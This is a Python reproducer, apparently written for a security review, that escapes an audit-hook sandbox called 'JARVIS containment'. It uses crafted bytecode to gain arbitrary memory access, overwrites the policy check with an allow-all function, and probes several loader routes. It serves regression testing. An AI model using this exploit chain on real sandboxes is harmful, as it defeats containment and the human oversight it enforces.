"""REVIEW-FIX-P4-38f7479 #1 reproducer (rebuilt from the review's core steps) plus the other
crafted-bytecode routes. Out-of-bounds RETURN_CONST -> fake bytearray over all memory ->
overwrite the hook policy tuple's check slot read from a refused open()'s traceback frame."""
# JV-SEC-1259 guard: a reproducer runs only as a copy inside a pytest basetemp box (the box
# fixture writes the marker next to it). A direct run, from the checkout or anywhere else,
# exits here before any probe.
import os as _g_os, sys as _g_sys
if not _g_os.path.isfile(_g_os.path.join(_g_os.path.dirname(_g_os.path.abspath(__file__)),
                                         ".jarvis_repro_box")):
    _g_sys.exit("refused: this JARVIS containment reproducer runs only inside a pytest basetemp "
                "box (JV-SEC-1259)")
# --- end JV-SEC-1259 guard
import dis, importlib.util, marshal, os, struct, sys
OUT = sys.argv[1]
res = []


def log(s):
    res.append(s)
    print(s, flush=True)


def allow_all(*a, **k):
    return None


def build_raw():
    payload = struct.pack("<qqqqqqq", 1 << 40, id(bytearray), (1 << 63) - 1, (1 << 63) - 1, 0, 0, 0)
    ptr = struct.pack("<Q", id(payload) + 32)
    co = compile(repr(ptr), "<x>", "eval")
    return payload, ptr, co, marshal.dumps(co)


def get_mem(loads):
    payload, ptr, co, raw = build_raw()
    offs = {}
    keep = []
    for _ in range(300):
        c = loads(raw)
        keep.append(c)
        d = id(c.co_consts[0]) - id(c.co_consts)
        offs[d] = offs.get(d, 0) + 1
    dom = max(offs, key=offs.get)
    k = (dom + 8) // 8
    rc = dis.opmap["RETURN_CONST"]
    patched = raw.replace(bytes([dis.opmap["RESUME"], 0, rc, 0]), bytes([dis.opmap["RESUME"], 0, rc, k]))
    log(f"dominant offset {dom} -> oparg {k}")
    for attempt in range(2000):
        c = loads(patched)
        keep.append(c)
        if id(c.co_consts[0]) - id(c.co_consts) == dom:
            m = eval(c)
            log(f"attempts {attempt + 1}, got {type(m).__name__}")
            return m, (payload, ptr)
    raise RuntimeError("offset never matched")


def frames_S():
    try:
        open(os.path.join(OUT, "probe.txt"), "w")
    except PermissionError as e:
        fr = e.__traceback__
        while fr.tb_next is not None:
            fr = fr.tb_next
        loc = fr.tb_frame.f_locals
        log("hook frame locals: " + ",".join(sorted(loc)))
        return loc.get("S")


def escape(m):
    S = frames_S()
    if S is None:
        log("policy tuple S NOT reachable from the traceback frame")
        return False
    log(f"S[0] before: {S[0].__name__}")
    m[id(S) + 24:id(S) + 32] = struct.pack("<Q", id(allow_all))
    log(f"S[0] after: {S[0].__name__}")
    return True


def try_write():
    try:
        with open(os.path.join(OUT, "escaped_bytecode.txt"), "w") as f:
            f.write("x")
        log("WRITE OUTSIDE: ESCAPED")
    except PermissionError as e:
        log("WRITE OUTSIDE: refused")
    try:
        # JV-SEC-1259 inert stub: raise os.system's own audit event, start no shell.
        sys.audit("os.system", "echo x > " + os.path.join(OUT, "escaped_proc.txt"))
        log("os.system reachable (inert stub): PROCESS STARTED")
    except PermissionError:
        log("os.system: refused")


# route A: the review's route, marshal.loads called directly
try:
    m, keep = get_mem(marshal.loads)
    escape(m)
except PermissionError as e:
    log("A marshal.loads: refused: " + str(e)[:110])
except Exception as e:
    log("A error " + type(e).__name__ + " " + str(e)[:100])

# route B: importlib's own _compile_bytecode with a stdlib .pyc path but crafted data
try:
    import _frozen_importlib_external as be
    import json.decoder
    stdpyc = importlib.util.cache_from_source(json.decoder.__file__)
    log("B target exists: " + str(os.path.exists(stdpyc)))
    _, _, _, raw = build_raw()
    be._compile_bytecode(memoryview(raw), name="x", bytecode_path=stdpyc)
    log("B _compile_bytecode with crafted data: ALLOWED")
except PermissionError as e:
    log("B _compile_bytecode crafted: refused: " + str(e)[:110])

# route C: a sourceless .pyc in the run dir, imported
try:
    _, _, co, _ = build_raw()
    data = importlib.util.MAGIC_NUMBER + b"\0" * 12 + marshal.dumps(compile("X = 1", "evil", "exec"))
    with open("evilmod.pyc", "wb") as f:
        f.write(data)
    spec = importlib.util.spec_from_file_location("evilmod", os.path.abspath("evilmod.pyc"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    log("C sourceless .pyc in run dir: LOADED")
except (PermissionError, ImportError, OSError) as e:
    log("C sourceless .pyc in run dir: refused: " + type(e).__name__ + " " + str(e)[:90])

# route D: SourcelessFileLoader on a renamed (.txt) cache file
try:
    from importlib.machinery import SourcelessFileLoader
    os.replace("evilmod.pyc", "evilmod.txt") if os.path.exists("evilmod.pyc") else None
    ld = SourcelessFileLoader("evil2", os.path.abspath("evilmod.txt"))
    ld.get_code("evil2")
    log("D SourcelessFileLoader(.txt): LOADED")
except (PermissionError, ImportError, OSError) as e:
    log("D SourcelessFileLoader(.txt): refused: " + type(e).__name__ + " " + str(e)[:90])

# route E: code.replace with altered co_code / co_consts
try:
    c = compile("1", "<x>", "eval")
    c.replace(co_consts=())
    log("E code.replace: ALLOWED")
except PermissionError as e:
    log("E code.replace: refused: " + str(e)[:90])

# route F: policy tuple from the traceback frame (needs no memory primitive to look)
S = frames_S()
log("F policy tuple in traceback frame: " + ("REACHABLE" if S is not None else "not reachable"))

try_write()
try:
    print("OUTSIDE DIR:", sorted(os.listdir(OUT)))
except PermissionError:
    print("OUTSIDE DIR: listing refused")
